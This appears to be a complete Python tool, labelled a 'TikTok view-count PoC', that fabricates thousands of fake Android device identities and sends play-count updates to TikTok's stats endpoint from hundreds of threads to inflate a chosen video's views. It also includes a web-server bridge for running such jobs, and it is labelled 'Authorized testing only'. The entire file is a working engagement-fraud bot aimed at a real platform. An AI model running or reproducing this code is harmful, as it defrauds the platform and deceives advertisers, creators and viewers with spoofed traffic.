from __future__ import annotations

import argparse
import itertools
import json
import random
import re
import string
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from typing import List, Tuple

import requests
from requests.adapters import HTTPAdapter


HOSTS = [
    "api19.tiktokv.com",
    "api16-normal-c-useast1a.tiktokv.com",
    "api19-core-useast5.us.tiktokv.com",
    "api16-normal-c-useast5.us.tiktokv.com",
]
ENDPOINT_PATH = "/aweme/v1/aweme/stats"
TIMEOUT = 5
DEFAULT_WORKERS = 500
DEFAULT_SESSIONS = 16
DEVICE_POOL_SIZE = 5000

BUILDS = [247, 312, 322, 357, 358, 415, 422, 444, 466]
VID_REGEX = re.compile(r"(?:/video/|v=)(\d{10,30})")
NUMERIC_ID = re.compile(r"^\d{10,30}$")

ANDROID_MODELS: List[Tuple[str, str]] = [
    ("SM-F926B", "samsung"), ("SM-G998B", "samsung"), ("SM-G991B", "samsung"),
    ("SM-A536B", "samsung"), ("SM-A546B", "samsung"), ("SM-S918B", "samsung"),
    ("SM-G781B", "samsung"),
    ("Pixel 7", "google"), ("Pixel 6", "google"), ("Pixel 8", "google"),
    ("Pixel 8 Pro", "google"), ("Pixel 7a", "google"),
    ("Redmi Note 12", "xiaomi"), ("Redmi Note 11", "xiaomi"),
    ("Redmi Note 13", "xiaomi"), ("POCO F5", "xiaomi"), ("POCO F6", "xiaomi"),
    ("POCO X5", "xiaomi"),
    ("OnePlus 11", "oneplus"), ("OnePlus 10", "oneplus"),
    ("OnePlus 12", "oneplus"), ("OnePlus 9", "oneplus"),
    ("OPPO Find X5", "oppo"), ("OPPO Find X6", "oppo"), ("OPPO Reno 8", "oppo"),
    ("vivo X80", "vivo"), ("vivo X90", "vivo"), ("vivo Y78", "vivo"),
    ("Honor 70", "honor"), ("Honor 90", "honor"), ("Honor Magic5", "honor"),
    ("Nothing Phone (2)", "nothing"), ("Nothing Phone (1)", "nothing"),
    ("Realme GT 2", "realme"), ("Realme 11", "realme"),
    ("Motorola Edge 40", "motorola"), ("Motorola Razr 40", "motorola"),
    ("Sony Xperia 1 V", "sony"), ("Sony Xperia 5 V", "sony"),
    ("Nokia X30", "nokia"), ("Nokia G60", "nokia"),
]

ANDROID_OS = ["10", "11", "12", "13", "14"]

REGIONS = [
    "US", "CA", "GB", "DE", "FR", "IT", "ES", "NL", "SE", "NO",
    "IN", "JP", "KR", "SG", "TH", "ID", "MY", "PH", "VN", "TW",
    "BR", "AR", "MX", "CO", "PE", "CL",
    "AU", "NZ", "RU", "TR", "UA",
]


def _digits(n: int) -> str:
    return "".join(random.choices(string.digits, k=n))


def _digits_nonzero(n: int) -> str:
    first = random.choice("123456789")
    rest = "".join(random.choices(string.digits, k=max(0, n - 1)))
    return first + rest


@dataclass(frozen=True)
class Device:
    did: str
    iid: str
    model: str
    brand: str
    os_version: str
    channel: str
    user_agent: str
    region: str

    @classmethod
    def random(cls) -> "Device":
        model, brand = random.choice(ANDROID_MODELS)
        osv = random.choice(ANDROID_OS)
        ua = (
            f"com.ss.android.ugc.trill/300804 "
            f"(Linux; U; Android {osv}; en_US; {model}; "
            f"Build/RP1A.200720.012; Cronet/58.0.2991.0)"
        )
        return cls(
            did=_digits_nonzero(19),
            iid=_digits_nonzero(19),
            model=model,
            brand=brand,
            os_version=osv,
            channel="googleplay",
            user_agent=ua,
            region=random.choice(REGIONS),
        )


class DevicePool:
    def __init__(self, size: int = DEVICE_POOL_SIZE):
        self._devices: List[Device] = [Device.random() for _ in range(size)]
        self._counter = itertools.count()

    def next(self) -> Device:
        return self._devices[next(self._counter) % len(self._devices)]


class HostPool:
    def __init__(self):
        self._cycle = itertools.cycle(HOSTS)
        self._lock = threading.Lock()

    def next(self) -> str:
        with self._lock:
            return next(self._cycle)


class Stats:
    __slots__ = ("sent", "failed", "timeouts", "errors", "_lock")

    def __init__(self) -> None:
        self.sent = 0
        self.failed = 0
        self.timeouts = 0
        self.errors = 0
        self._lock = threading.Lock()

    def hit(self, key: str) -> None:
        with self._lock:
            setattr(self, key, getattr(self, key) + 1)


class ViewSender:
    def __init__(self, pool: DevicePool, sessions: int = DEFAULT_SESSIONS):
        self._pool = pool
        self._hosts = HostPool()
        self._sessions = self._build_sessions(sessions)
        self._cycle = itertools.cycle(self._sessions)
        self._cycle_lock = threading.Lock()
        self.last_status = None
        self.last_body = None
        self.last_url = None
        self.last_headers_sent = None
        self.last_content_type = None
        self.last_params = None
        self.last_body_sent = None
        self.last_device = None
        self.last_build = None
        self.last_host = None
        self.last_tt_status = None
        self.last_tt_msg = None

    @staticmethod
    def _build_sessions(n: int) -> List[requests.Session]:
        out: List[requests.Session] = []
        for _ in range(n):
            s = requests.Session()
            ad = HTTPAdapter(pool_connections=200, pool_maxsize=200, max_retries=0)
            s.mount("https://", ad)
            s.mount("http://", ad)
            out.append(s)
        return out

    def _session(self) -> requests.Session:
        with self._cycle_lock:
            return next(self._cycle)

    def send(self, video_id: str, stats: Stats, delta_field: str = "play_delta") -> None:
        dev = self._pool.next()
        host = self._hosts.next()
        build = random.choice(BUILDS)

        params = {
            "app_language": "fr",
            "iid": dev.iid,
            "device_id": dev.did,
            "channel": dev.channel,
            "device_type": dev.model,
            "ac": "wifi",
            "os_version": dev.os_version,
            "version_code": str(build),
            "app_name": "trill",
            "device_brand": dev.brand,
            "ssmix": "a",
            "device_platform": "android",
            "aid": "1180",
            "as": "a1iosdfgh",
            "cp": "androide1",
        }
        body = {
            "manifest_version_code": str(build),
            "update_version_code": f"{build}0",
            delta_field: "1",
            "item_id": video_id,
            "version_code": str(build),
            "aweme_type": "0",
        }
        headers = {
            "Host": host,
            "Connection": "keep-alive",
            "Accept-Encoding": "gzip",
            "X-SS-REQ-TICKET": str(int(time.time() * 1000)),
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "User-Agent": dev.user_agent,
        }

        url = f"https://{host}{ENDPOINT_PATH}"

        self.last_tt_status = None
        self.last_tt_msg = None
        self.last_host = host

        try:
            r = self._session().post(
                url,
                params=params,
                data=body,
                headers=headers,
                timeout=TIMEOUT,
            )
        except requests.Timeout:
            stats.hit("timeouts")
            self.last_status = -1
            self.last_body = "TIMEOUT"
            self.last_url = url
            self.last_headers_sent = headers
            self.last_content_type = ""
            self.last_params = params
            self.last_body_sent = body
            self.last_device = dev
            self.last_build = build
            return
        except requests.RequestException as e:
            stats.hit("errors")
            self.last_status = -2
            self.last_body = f"EXCEPTION: {e}"
            self.last_url = url
            self.last_headers_sent = headers
            self.last_content_type = ""
            self.last_params = params
            self.last_body_sent = body
            self.last_device = dev
            self.last_build = build
            return

        self.last_status = r.status_code
        self.last_body = r.text[:2000]
        self.last_url = r.url
        self.last_headers_sent = headers
        self.last_content_type = r.headers.get("Content-Type", "")
        self.last_params = params
        self.last_body_sent = body
        self.last_device = dev
        self.last_build = build

        accepted = False
        try:
            data = json.loads(self.last_body)
            self.last_tt_status = data.get("status_code")
            self.last_tt_msg = data.get("status_msg")
            accepted = self.last_tt_status == 0
        except Exception:
            accepted = False

        if r.status_code == 200 and accepted:
            stats.hit("sent")
        else:
            stats.hit("failed")


def resolve_video_id(text: str) -> str:
    text = text.strip()
    if NUMERIC_ID.fullmatch(text):
        return text
    if "tiktok.com/" not in text:
        raise ValueError("not a tiktok link or numeric id")
    r = requests.get(
        text,
        timeout=10,
        allow_redirects=True,
        headers={"User-Agent": "Mozilla/5.0"},
    )
    m = VID_REGEX.search(r.url)
    if not m:
        m = VID_REGEX.search(r.text)
    if not m:
        raise ValueError("couldn't extract video id from final url")
    return m.group(1)


def run(video_id: str, target: int, workers: int = DEFAULT_WORKERS) -> int:
    pool = DevicePool()
    sender = ViewSender(pool)
    stats = Stats()
    stop = threading.Event()
    start = time.monotonic()

    def reporter() -> None:
        while not stop.is_set():
            elapsed = time.monotonic() - start
            rate = stats.sent / elapsed if elapsed > 0 else 0.0
            pct = min(100.0, stats.sent / target * 100 if target else 0)
            sys.stdout.write(
                f"\r  views: {stats.sent}/{target} ({pct:.0f}%)  rate: {rate:.0f}/s  "
            )
            sys.stdout.flush()
            time.sleep(0.25)

    rep = threading.Thread(target=reporter, daemon=True)
    rep.start()

    def worker() -> None:
        while stats.sent < target:
            sender.send(video_id, stats)

    try:
        with ThreadPoolExecutor(max_workers=workers) as ex:
            futs = [ex.submit(worker) for _ in range(workers)]
            for f in futs:
                f.result()
    finally:
        stop.set()
        rep.join(timeout=1)

    elapsed = time.monotonic() - start
    rate = stats.sent / elapsed if elapsed > 0 else 0.0
    pct = min(100.0, stats.sent / target * 100 if target else 0)
    print(f"\r  views: {stats.sent}/{target} ({pct:.0f}%)  rate: {rate:.0f}/s   ")
    return stats.sent


def cli() -> int:
    p = argparse.ArgumentParser(
        prog="view_poc",
        description="TikTok view-count PoC. Authorized testing only.",
    )
    p.add_argument("target", help="TikTok URL or numeric video id")
    p.add_argument("amount", type=int, help="how many views to attempt")
    p.add_argument(
        "-w", "--workers",
        type=int, default=DEFAULT_WORKERS,
        help=f"worker thread count (default {DEFAULT_WORKERS})",
    )
    args = p.parse_args()

    try:
        vid = resolve_video_id(args.target)
    except Exception as e:
        print(f"  [!] {e}", file=sys.stderr)
        return 2

    print(f"  [+] resolved video id: {vid}")
    print(f"  [*] sending {args.amount} views with {args.workers} workers")

    try:
        sent = run(vid, args.amount, args.workers)
    except KeyboardInterrupt:
        print("\n  [!] interrupted")
        return 130

    print(f"  [+] done - {sent} views accepted")
    return 0


# ─────────────────────────────────────────────────────────────
#  Puente web — lo que server.py importa. El PoC de arriba queda intacto.
# ─────────────────────────────────────────────────────────────

BANNER = r"""
▄▄▄█████▓ ██ ▄█▀      ██▒   █▓ ██▓▓█████  █     █░ ▄▄▄▄    ▒█████  ▄▄▄█████▓
▓  ██▒ ▓▒ ██▄█▒      ▓██░   █▒▓██▒▓█   ▀ ▓█░ █ ░█░▓█████▄ ▒██▒  ██▒▓  ██▒ ▓▒
▒ ▓██░ ▒░▓███▄░       ▓██  █▒░▒██▒▒███   ▒█░ █ ░█ ▒██▒ ▄██▒██░  ██▒▒ ▓██░ ▒░
░ ▓██▓ ░ ▓██ █▄        ▒██ █░░░██░▒▓█  ▄ ░█░ █ ░█ ▒██░█▀  ▒██   ██░░ ▓██▓ ░
  ▒██▒ ░ ▒██▒ █▄ ██▓    ▒▀█░  ░██░░▒████▒░░██▒██▓ ░▓█  ▀█▓░ ████▓▒░  ▒██▒ ░
  ▒ ░░   ▒ ▒▒ ▓▒ ▒▓▒    ░ ▐░  ░▓  ░░ ▒░ ░░ ▓░▒ ▒  ░▒▓███▀▒░ ▒░▒░▒░   ▒ ░░
    ░    ░ ░▒ ▒░ ░▒     ░ ░░   ▒ ░ ░ ░  ░  ▒ ░ ░  ▒░▒   ░   ░ ▒ ▒░     ░
  ░      ░ ░░ ░  ░        ░░   ▒ ░   ░     ░   ░   ░    ░ ░ ░ ░ ▒    ░
         ░  ░     ░        ░   ░     ░  ░    ░     ░          ░ ░
                  ░       ░                             ░
"""


def get_banner() -> str:
    return BANNER.strip("\n")


def generate_devices(amount: int) -> list:
    amount = max(1, min(5000, int(amount)))
    out = []
    for _ in range(amount):
        d = Device.random()
        out.append({
            "device_id": d.did,
            "iid": d.iid,
            "device_type": d.model,
            "device_brand": d.brand,
            "os_version": d.os_version,
            "channel": d.channel,
            "user_agent": d.user_agent,
            "platform": "android",
            "region": d.region,
        })
    return out


def probe_request(vid: str, delta_field: str = "play_delta") -> dict:
    pool = DevicePool(1)
    sender = ViewSender(pool, sessions=1)
    stats = Stats()
    sender.send(vid, stats, delta_field)

    body = sender.last_body or ""
    status_code = sender.last_tt_status
    status_msg = sender.last_tt_msg
    ok = status_code == 0

    return {
        "vid": vid,
        "delta_field": delta_field,
        "status": sender.last_status,
        "ok_status_code_0": ok,
        "ok_unsigned": ok,
        "tt_status_code": status_code,
        "tt_status_msg": status_msg,
        "content_type": sender.last_content_type or "",
        "body_preview": body,
        "url": sender.last_url,
        "host": sender.last_host,
        "headers_sent": sender.last_headers_sent,
        "params_sent": sender.last_params,
        "body_sent": sender.last_body_sent,
        "mode": "unsigned-legacy",
        "build": sender.last_build,
        "device": {
            "device_id": sender.last_device.did if sender.last_device else None,
            "iid": sender.last_device.iid if sender.last_device else None,
            "device_type": sender.last_device.model if sender.last_device else None,
            "os_version": sender.last_device.os_version if sender.last_device else None,
            "ua": sender.last_device.user_agent if sender.last_device else None,
            "channel": sender.last_device.channel if sender.last_device else None,
            "region": sender.last_device.region if sender.last_device else None,
        } if sender.last_device else None,
    }


class Job:
    def __init__(self, vid, target, workers, delta_field):
        self.vid = vid
        self.target = target
        self.conc = workers
        self.delta_field = delta_field
        self.stats = Stats()
        self.stop = threading.Event()
        self.started = time.time()
        self.finished = False
        self.error = None
        self._pool = DevicePool()
        self._sender = ViewSender(self._pool)
        self._executor = None

    def snapshot(self):
        elapsed = time.time() - self.started
        sent = self.stats.sent
        return {
            "vid": self.vid,
            "target": self.target,
            "sent": sent,
            "failed": self.stats.failed,
            "timeouts": self.stats.timeouts,
            "errors": self.stats.errors,
            "elapsed": round(elapsed, 1),
            "rate": round(sent / elapsed, 1) if elapsed else 0,
            "mode": "unsigned-legacy",
            "finished": self.finished,
            "error": self.error,
        }


def start_job(vid, target, workers, delta_field):
    job = Job(vid, target, workers, delta_field)
    ex = ThreadPoolExecutor(max_workers=max(1, int(workers)))
    job._executor = ex

    def worker():
        while not job.stop.is_set() and job.stats.sent < target:
            job._sender.send(vid, job.stats, delta_field)

    def monitor():
        futs = [ex.submit(worker) for _ in range(max(1, int(workers)))]
        try:
            for f in futs:
                f.result()
        except Exception as e:
            job.error = str(e)
        finally:
            job.finished = True
            try:
                ex.shutdown(wait=False)
            except Exception:
                pass

    threading.Thread(target=monitor, daemon=True).start()
    return job


if __name__ == "__main__":
    raise SystemExit(cli())
